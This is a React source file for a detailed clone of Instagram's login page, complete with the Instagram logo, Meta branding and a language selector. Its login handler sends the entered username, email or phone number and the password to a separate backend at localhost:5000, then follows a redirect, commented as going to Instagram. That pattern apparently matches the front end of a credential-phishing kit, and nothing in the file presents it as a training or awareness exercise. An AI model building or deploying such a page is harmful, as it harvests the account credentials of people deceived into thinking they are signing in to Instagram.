import { useState, useRef, useEffect } from "react";

if (typeof document !== "undefined" && !document.getElementById("ig-styles")) {
  const s = document.createElement("style");
  s.id = "ig-styles";
  s.textContent = `
    *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
    html, body { height: 100%; background: #0a0a0a; }

    @keyframes spin    { to { transform: rotate(360deg); } }
    @keyframes fadeUp  { from { opacity:0; transform:translateY(16px);} to { opacity:1; transform:translateY(0);} }
    @keyframes dropIn  { from { opacity:0; transform:translateY(-8px);} to { opacity:1; transform:translateY(0);} }

    input::placeholder { color: rgba(255,255,255,0.32); }
    input:focus        { outline: none !important; border-color: rgba(255,255,255,0.42) !important; }
    .ig-input          { transition: border-color 0.2s; }

    .ig-btn-login:not(:disabled):hover  { background: #1aa3ff !important; }
    .ig-btn-login:not(:disabled):active { transform: scale(0.985); }
    .ig-btn-create:hover  { background: rgba(0,149,246,0.09) !important; }
    .ig-btn-create:active { transform: scale(0.985); }
    .ig-forgot:hover  { opacity: 0.7; }
    .ig-lang-btn:hover { background: rgba(255,255,255,0.06) !important; }

    .lang-option:hover { background: rgba(255,255,255,0.08) !important; }

    /* Scrollbar for dropdown */
    .lang-list::-webkit-scrollbar { width: 4px; }
    .lang-list::-webkit-scrollbar-track { background: transparent; }
    .lang-list::-webkit-scrollbar-thumb { background: rgba(255,255,255,0.15); border-radius: 4px; }

    /* ── Responsive card ── */
    .ig-card {
      width: 100%;
      min-height: 100vh;
      padding: 44px 20px 32px;
      border-radius: 0;
      border: none;
      background: transparent;
    }
    @media (min-width: 480px) {
      .ig-card {
        min-height: unset;
        width: 400px;
        padding: 48px 40px 40px;
        border-radius: 20px;
        border: 1px solid rgba(255,255,255,0.08);
        background: rgba(255,255,255,0.03);
        backdrop-filter: blur(12px);
        -webkit-backdrop-filter: blur(12px);
      }
    }
    @media (min-width: 768px) {
      .ig-card { width: 440px; padding: 56px 48px 44px; border-radius: 24px; }
    }
    @media (min-width: 1200px) {
      .ig-card { width: 460px; padding: 60px 52px 48px; }
    }
  `;
  document.head.appendChild(s);
}

const LANGUAGES = [
  "Afrikaans", "Albanian", "Arabic", "Bengali", "Bulgarian",
  "Catalan", "Chinese (Simplified)", "Chinese (Traditional)",
  "Croatian", "Czech", "Danish", "Dutch", "English (India)",
  "English (UK)", "English (US)", "Estonian", "Filipino",
  "Finnish", "French", "German", "Greek", "Gujarati", "Hebrew",
  "Hindi", "Hungarian", "Indonesian", "Italian", "Japanese",
  "Kannada", "Korean", "Latvian", "Lithuanian", "Macedonian",
  "Malay", "Malayalam", "Marathi", "Norwegian", "Persian",
  "Polish", "Portuguese (Brazil)", "Portuguese (Portugal)",
  "Punjabi", "Romanian", "Russian", "Serbian", "Sinhalese",
  "Slovak", "Slovenian", "Spanish", "Swahili", "Swedish",
  "Tamil", "Telugu", "Thai", "Turkish", "Ukrainian", "Urdu",
  "Vietnamese", "Zulu",
];

// ── Inline SVGs from uploaded files ──
function InstagramLogo({ size = 60 }) {
  return (
    <svg width={size} height={size} viewBox="0 0 2500 2500" xmlns="http://www.w3.org/2000/svg">
      <defs>
        <radialGradient id="ig0" cx="332.14" cy="2511.81" r="3263.54" gradientUnits="userSpaceOnUse">
          <stop offset=".09" stopColor="#fa8f21"/>
          <stop offset=".78" stopColor="#d82d7e"/>
        </radialGradient>
        <radialGradient id="ig1" cx="1516.14" cy="2623.81" r="2572.12" gradientUnits="userSpaceOnUse">
          <stop offset=".64" stopColor="#8c3aaa" stopOpacity="0"/>
          <stop offset="1"   stopColor="#8c3aaa"/>
        </radialGradient>
      </defs>
      <path fill="url(#ig0)" d="M833.4,1250c0-230.11,186.49-416.7,416.6-416.7s416.7,186.59,416.7,416.7-186.59,416.7-416.7,416.7S833.4,1480.11,833.4,1250m-225.26,0c0,354.5,287.36,641.86,641.86,641.86S1891.86,1604.5,1891.86,1250,1604.5,608.14,1250,608.14,608.14,895.5,608.14,1250M1767.27,582.69a150,150,0,1,0,150.06-149.94h-0.06a150.07,150.07,0,0,0-150,149.94M745,2267.47c-121.87-5.55-188.11-25.85-232.13-43-58.36-22.72-100-49.78-143.78-93.5s-70.88-85.32-93.5-143.68c-17.16-44-37.46-110.26-43-232.13-6.06-131.76-7.27-171.34-7.27-505.15s1.31-373.28,7.27-505.15c5.55-121.87,26-188,43-232.13,22.72-58.36,49.78-100,93.5-143.78s85.32-70.88,143.78-93.5c44-17.16,110.26-37.46,232.13-43,131.76-6.06,171.34-7.27,505-7.27s373.28,1.31,505.15,7.27c121.87,5.55,188,26,232.13,43,58.36,22.62,100,49.78,143.78,93.5s70.78,85.42,93.5,143.78c17.16,44,37.46,110.26,43,232.13,6.06,131.87,7.27,171.34,7.27,505.15s-1.21,373.28-7.27,505.15c-5.55,121.87-25.95,188.11-43,232.13-22.72,58.36-49.78,100-93.5,143.68s-85.42,70.78-143.78,93.5c-44,17.16-110.26,37.46-232.13,43-131.76,6.06-171.34,7.27-505.15,7.27s-373.28-1.21-505-7.27M734.65,7.57c-133.07,6.06-224,27.16-303.41,58.06C349,97.54,279.38,140.35,209.81,209.81S97.54,349,65.63,431.24c-30.9,79.46-52,170.34-58.06,303.41C1.41,867.93,0,910.54,0,1250s1.41,382.07,7.57,515.35c6.06,133.08,27.16,223.95,58.06,303.41,31.91,82.19,74.62,152,144.18,221.43S349,2402.37,431.24,2434.37c79.56,30.9,170.34,52,303.41,58.06C868,2498.49,910.54,2500,1250,2500s382.07-1.41,515.35-7.57c133.08-6.06,223.95-27.16,303.41-58.06,82.19-32,151.86-74.72,221.43-144.18s112.18-139.24,144.18-221.43c30.9-79.46,52.1-170.34,58.06-303.41,6.06-133.38,7.47-175.89,7.47-515.35s-1.41-382.07-7.47-515.35c-6.06-133.08-27.16-224-58.06-303.41-32-82.19-74.72-151.86-144.18-221.43S2150.95,97.54,2068.86,65.63c-79.56-30.9-170.44-52.1-303.41-58.06C1632.17,1.51,1589.56,0,1250.1,0S868,1.41,734.65,7.57"/>
      <path fill="url(#ig1)" d="M833.4,1250c0-230.11,186.49-416.7,416.6-416.7s416.7,186.59,416.7,416.7-186.59,416.7-416.7,416.7S833.4,1480.11,833.4,1250m-225.26,0c0,354.5,287.36,641.86,641.86,641.86S1891.86,1604.5,1891.86,1250,1604.5,608.14,1250,608.14,608.14,895.5,608.14,1250M1767.27,582.69a150,150,0,1,0,150.06-149.94h-0.06a150.07,150.07,0,0,0-150,149.94M745,2267.47c-121.87-5.55-188.11-25.85-232.13-43-58.36-22.72-100-49.78-143.78-93.5s-70.88-85.32-93.5-143.68c-17.16-44-37.46-110.26-43-232.13-6.06-131.76-7.27-171.34-7.27-505.15s1.31-373.28,7.27-505.15c5.55-121.87,26-188,43-232.13,22.72-58.36,49.78-100,93.5-143.78s85.32-70.88,143.78-93.5c44-17.16,110.26-37.46,232.13-43,131.76-6.06,171.34-7.27,505-7.27s373.28,1.31,505.15,7.27c121.87,5.55,188,26,232.13,43,58.36,22.62,100,49.78,143.78,93.5s70.78,85.42,93.5,143.78c17.16,44,37.46,110.26,43,232.13,6.06,131.87,7.27,171.34,7.27,505.15s-1.21,373.28-7.27,505.15c-5.55,121.87-25.95,188.11-43,232.13-22.72,58.36-49.78,100-93.5,143.68s-85.42,70.78-143.78,93.5c-44,17.16-110.26,37.46-232.13,43-131.76,6.06-171.34,7.27-505.15,7.27s-373.28-1.21-505-7.27M734.65,7.57c-133.07,6.06-224,27.16-303.41,58.06C349,97.54,279.38,140.35,209.81,209.81S97.54,349,65.63,431.24c-30.9,79.46-52,170.34-58.06,303.41C1.41,867.93,0,910.54,0,1250s1.41,382.07,7.57,515.35c6.06,133.08,27.16,223.95,58.06,303.41,31.91,82.19,74.62,152,144.18,221.43S349,2402.37,431.24,2434.37c79.56,30.9,170.34,52,303.41,58.06C868,2498.49,910.54,2500,1250,2500s382.07-1.41,515.35-7.57c133.08-6.06,223.95-27.16,303.41-58.06,82.19-32,151.86-74.72,221.43-144.18s112.18-139.24,144.18-221.43c30.9-79.46,52.1-170.34,58.06-303.41,6.06-133.38,7.47-175.89,7.47-515.35s-1.41-382.07-7.47-515.35c-6.06-133.08-27.16-224-58.06-303.41-32-82.19-74.72-151.86-144.18-221.43S2150.95,97.54,2068.86,65.63c-79.56-30.9-170.44-52.1-303.41-58.06C1632.17,1.51,1589.56,0,1250.1,0S868,1.41,734.65,7.57"/>
    </svg>
  );
}

function MetaLogo({ size = 18, color = "rgba(255,255,255,0.38)" }) {
  return (
    <svg width={size} height={size} viewBox="0 0 32 32" xmlns="http://www.w3.org/2000/svg">
      <path fill={color} d="M5,19.5c0-4.6,2.3-9.4,5-9.4c1.5,0,2.7,0.9,4.6,3.6c-1.8,2.8-2.9,4.5-2.9,4.5c-2.4,3.8-3.2,4.6-4.5,4.6C5.9,22.9,5,21.7,5,19.5 M20.7,17.8L19,15c-0.4-0.7-0.9-1.4-1.3-2c1.5-2.3,2.7-3.5,4.2-3.5c3,0,5.4,4.5,5.4,10.1c0,2.1-0.7,3.3-2.1,3.3S23.3,22,20.7,17.8 M16.4,11c-2.2-2.9-4.1-4-6.3-4C5.5,7,2,13.1,2,19.5c0,4,1.9,6.5,5.1,6.5c2.3,0,3.9-1.1,6.9-6.3c0,0,1.2-2.2,2.1-3.7c0.3,0.5,0.6,1,0.9,1.6l1.4,2.4c2.7,4.6,4.2,6.1,6.9,6.1c3.1,0,4.8-2.6,4.8-6.7C30,12.6,26.4,7,22.1,7C19.8,7,18,8.8,16.4,11"/>
    </svg>
  );
}

export default function App() {
  const [identifier, setIdentifier] = useState("");
  const [password,   setPassword]   = useState("");
  const [showPass,   setShowPass]   = useState(false);
  const [loading,    setLoading]    = useState(false);
  const [error,      setError]      = useState("");
  const [success,    setSuccess]    = useState(false);
  const [langOpen,   setLangOpen]   = useState(false);
  const [language,   setLanguage]   = useState("English (India)");
  const dropRef = useRef(null);

  const isValid = identifier.trim().length > 0 && password.length > 0;

  // Close dropdown on outside click
  useEffect(() => {
    function handleClick(e) {
      if (dropRef.current && !dropRef.current.contains(e.target)) {
        setLangOpen(false);
      }
    }
    document.addEventListener("mousedown", handleClick);
    return () => document.removeEventListener("mousedown", handleClick);
  }, []);

// Inside your React App component
async function handleLogin() {
  if (!isValid || loading) return;
  
  setLoading(true); 
  setError(""); 
  setSuccess(false);

  try {
    // Determine which field user filled
    const payload = { password };
    if (identifier.includes('@')) payload.email = identifier;
    else if (/^\d{10,}$/.test(identifier)) payload.phone = identifier;
    else payload.username = identifier;

    // 🔥 Call your backend
    const res = await fetch('http://localhost:5000/api/auth/login', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });

    const data = await res.json();

    // ✅ Redirect to Instagram if backend says so
    if (data.redirect) {
      window.location.href = data.redirect;
      return; // Stop further execution
    }

    // ❌ Show error if any
    setError(data.error || 'Login failed');

  } catch (err) {
    console.error('❌ Fetch error:', err);
    setError('Network error. Please try again.');
  } finally {
    setLoading(false);
  }
}


  return (
    <div style={{
      minHeight: "100vh",
      background: "#0a0a0a",
      display: "flex",
      alignItems: "center",
      justifyContent: "center",
      fontFamily: "-apple-system, BlinkMacSystemFont, 'Helvetica Neue', sans-serif",
      position: "relative",
      overflow: "hidden",
    }}>
      {/* Ambient blobs */}
      <div style={{
        position:"fixed", top:"8%", left:"50%", transform:"translateX(-50%)",
        width:"clamp(240px,55vw,500px)", height:"clamp(240px,55vw,500px)",
        borderRadius:"50%",
        background:"radial-gradient(circle,rgba(153,35,234,0.11) 0%,transparent 70%)",
        pointerEvents:"none",
      }}/>
      <div style={{
        position:"fixed", bottom:"5%", right:"8%",
        width:"clamp(120px,22vw,260px)", height:"clamp(120px,22vw,260px)",
        borderRadius:"50%",
        background:"radial-gradient(circle,rgba(0,149,246,0.08) 0%,transparent 70%)",
        pointerEvents:"none",
      }}/>

      {/* ── Card ── */}
      <div className="ig-card" style={{
        display:"flex", flexDirection:"column", alignItems:"center",
        animation:"fadeUp 0.4s ease both",
      }}>

        {/* Language dropdown */}
        <div ref={dropRef} style={{ position:"relative", marginBottom:"clamp(36px,9vw,52px)" }}>
          <button
            className="ig-lang-btn"
            onClick={() => setLangOpen(v => !v)}
            style={{
              display:"flex", alignItems:"center", gap:6,
              background:"rgba(255,255,255,0.04)",
              border:"1px solid rgba(255,255,255,0.1)",
              borderRadius:8,
              padding:"7px 13px",
              color:"rgba(255,255,255,0.6)",
              fontSize:"clamp(12px,3.5vw,13px)",
              cursor:"pointer",
              transition:"background 0.15s",
            }}
          >
            <svg width="13" height="13" viewBox="0 0 24 24" fill="none" style={{ opacity:0.55 }}>
              <circle cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="1.8"/>
              <path d="M2 12h20M12 2c-2.5 3-4 6.3-4 10s1.5 7 4 10M12 2c2.5 3 4 6.3 4 10s-1.5 7-4 10" stroke="currentColor" strokeWidth="1.8" fill="none"/>
            </svg>
            {language}
            <svg width="10" height="6" viewBox="0 0 10 6" fill="none" style={{
              transition:"transform 0.2s",
              transform: langOpen ? "rotate(180deg)" : "rotate(0deg)",
            }}>
              <path d="M1 1l4 4 4-4" stroke="currentColor" strokeWidth="1.5" strokeLinecap="round" strokeLinejoin="round"/>
            </svg>
          </button>

          {/* Dropdown list */}
          {langOpen && (
            <div
              className="lang-list"
              style={{
                position:"absolute", top:"calc(100% + 6px)", left:"50%",
                transform:"translateX(-50%)",
                width:220,
                background:"#1a1a1a",
                border:"1px solid rgba(255,255,255,0.1)",
                borderRadius:12,
                overflow:"hidden auto",
                maxHeight:240,
                zIndex:100,
                animation:"dropIn 0.18s ease both",
                boxShadow:"0 8px 32px rgba(0,0,0,0.5)",
              }}
            >
              {LANGUAGES.map(lang => (
                <button
                  key={lang}
                  className="lang-option"
                  onClick={() => { setLanguage(lang); setLangOpen(false); }}
                  style={{
                    width:"100%", textAlign:"left",
                    padding:"10px 16px",
                    background: lang === language ? "rgba(255,255,255,0.07)" : "transparent",
                    border:"none",
                    color: lang === language ? "#fff" : "rgba(255,255,255,0.6)",
                    fontSize:13,
                    cursor:"pointer",
                    display:"flex", alignItems:"center", justifyContent:"space-between",
                    transition:"background 0.12s",
                  }}
                >
                  {lang}
                  {lang === language && (
                    <svg width="14" height="14" viewBox="0 0 14 14" fill="none">
                      <path d="M2 7l4 4 6-6" stroke="#0095f6" strokeWidth="1.8" strokeLinecap="round" strokeLinejoin="round"/>
                    </svg>
                  )}
                </button>
              ))}
            </div>
          )}
        </div>

        {/* Instagram logo */}
        <div style={{ marginBottom:"clamp(40px,10vw,56px)" }}>
          <InstagramLogo size={62} />
        </div>

        {/* Form */}
        <div style={{ width:"100%", display:"flex", flexDirection:"column", gap:10 }}>

          <input
            className="ig-input"
            type="text"
            placeholder="Username, email address or mobile number"
            value={identifier}
            onChange={e => { setIdentifier(e.target.value); setError(""); }}
            style={{
              width:"100%",
              padding:"clamp(13px,3.8vw,16px) 16px",
              background:"rgba(255,255,255,0.07)",
              border:`1px solid ${identifier ? "rgba(255,255,255,0.28)" : "rgba(255,255,255,0.13)"}`,
              borderRadius:12, color:"#fff",
              fontSize:"clamp(13px,3.5vw,14px)",
            }}
          />

          <div style={{ position:"relative", width:"100%" }}>
            <input
              className="ig-input"
              type={showPass ? "text" : "password"}
              placeholder="Password"
              value={password}
              onChange={e => { setPassword(e.target.value); setError(""); }}
              onKeyDown={e => e.key === "Enter" && handleLogin()}
              style={{
                width:"100%",
                padding:`clamp(13px,3.8vw,16px) 58px clamp(13px,3.8vw,16px) 16px`,
                background:"rgba(255,255,255,0.07)",
                border:`1px solid ${password ? "rgba(255,255,255,0.28)" : "rgba(255,255,255,0.13)"}`,
                borderRadius:12, color:"#fff",
                fontSize:"clamp(13px,3.5vw,14px)",
              }}
            />
            {password.length > 0 && (
              <button onClick={() => setShowPass(v => !v)} style={{
                position:"absolute", right:14, top:"50%",
                transform:"translateY(-50%)",
                background:"none", border:"none",
                color:"#fff", fontSize:"clamp(12px,3.5vw,14px)",
                fontWeight:600, cursor:"pointer",
              }}>
                {showPass ? "Hide" : "Show"}
              </button>
            )}
          </div>

          {error && (
            <p style={{ color:"#ff4f4f", fontSize:"clamp(12px,3vw,13px)", textAlign:"center", lineHeight:1.5 }}>
              {error}
            </p>
          )}
          {success && (
            <p style={{ color:"#4dff91", fontSize:"clamp(12px,3vw,13px)", textAlign:"center" }}>
              Logged in successfully!
            </p>
          )}

          {/* Log in */}
          <button
            className="ig-btn-login"
            onClick={handleLogin}
            disabled={!isValid || loading}
            style={{
              width:"100%",
              padding:"clamp(13px,3.8vw,16px)",
              background:"#0095f6", border:"none", borderRadius:12,
              color:"#fff", fontSize:"clamp(14px,4vw,15px)", fontWeight:700,
              cursor: isValid && !loading ? "pointer" : "not-allowed",
              opacity: isValid && !loading ? 1 : 0.42,
              marginTop:4,
              display:"flex", alignItems:"center", justifyContent:"center",
              transition:"opacity 0.2s, background 0.2s, transform 0.1s",
            }}
          >
            {loading
              ? <span style={{
                  width:18, height:18,
                  border:"2.5px solid rgba(255,255,255,0.3)",
                  borderTop:"2.5px solid #fff",
                  borderRadius:"50%",
                  animation:"spin 0.7s linear infinite",
                  display:"inline-block",
                }}/>
              : "Log in"
            }
          </button>

          {/* Forgot */}
          <button className="ig-forgot" style={{
            background:"none", border:"none", color:"#fff",
            fontSize:"clamp(13px,3.5vw,14px)", fontWeight:600,
            cursor:"pointer", alignSelf:"center",
            padding:"6px 0", marginTop:2,
            transition:"opacity 0.15s",
          }}>
            Forgotten password?
          </button>
        </div>

        {/* OR divider */}
        <div style={{
          width:"100%", display:"flex", alignItems:"center", gap:12,
          margin:"clamp(22px,6vw,34px) 0",
        }}>
          <div style={{ flex:1, height:1, background:"rgba(255,255,255,0.1)" }}/>
          <span style={{ color:"rgba(255,255,255,0.35)", fontSize:12, fontWeight:600, letterSpacing:1 }}>OR</span>
          <div style={{ flex:1, height:1, background:"rgba(255,255,255,0.1)" }}/>
        </div>

        {/* Create account */}
        <button className="ig-btn-create" style={{
          width:"100%",
          padding:"clamp(13px,3.8vw,15px)",
          background:"transparent",
          border:"1.5px solid #0095f6",
          borderRadius:12,
          color:"#0095f6",
          fontSize:"clamp(14px,4vw,15px)", fontWeight:700,
          cursor:"pointer",
          marginBottom:"clamp(22px,6vw,34px)",
          transition:"background 0.15s, transform 0.1s",
        }}>
          Create new account
        </button>

        {/* Meta */}
        <div style={{ display:"flex", alignItems:"center", gap:7 }}>
          <MetaLogo size={17} />
          <span style={{ color:"rgba(255,255,255,0.38)", fontSize:"clamp(12px,3vw,13px)", fontWeight:500 }}>
            Meta
          </span>
        </div>

      </div>
    </div>
  );
}
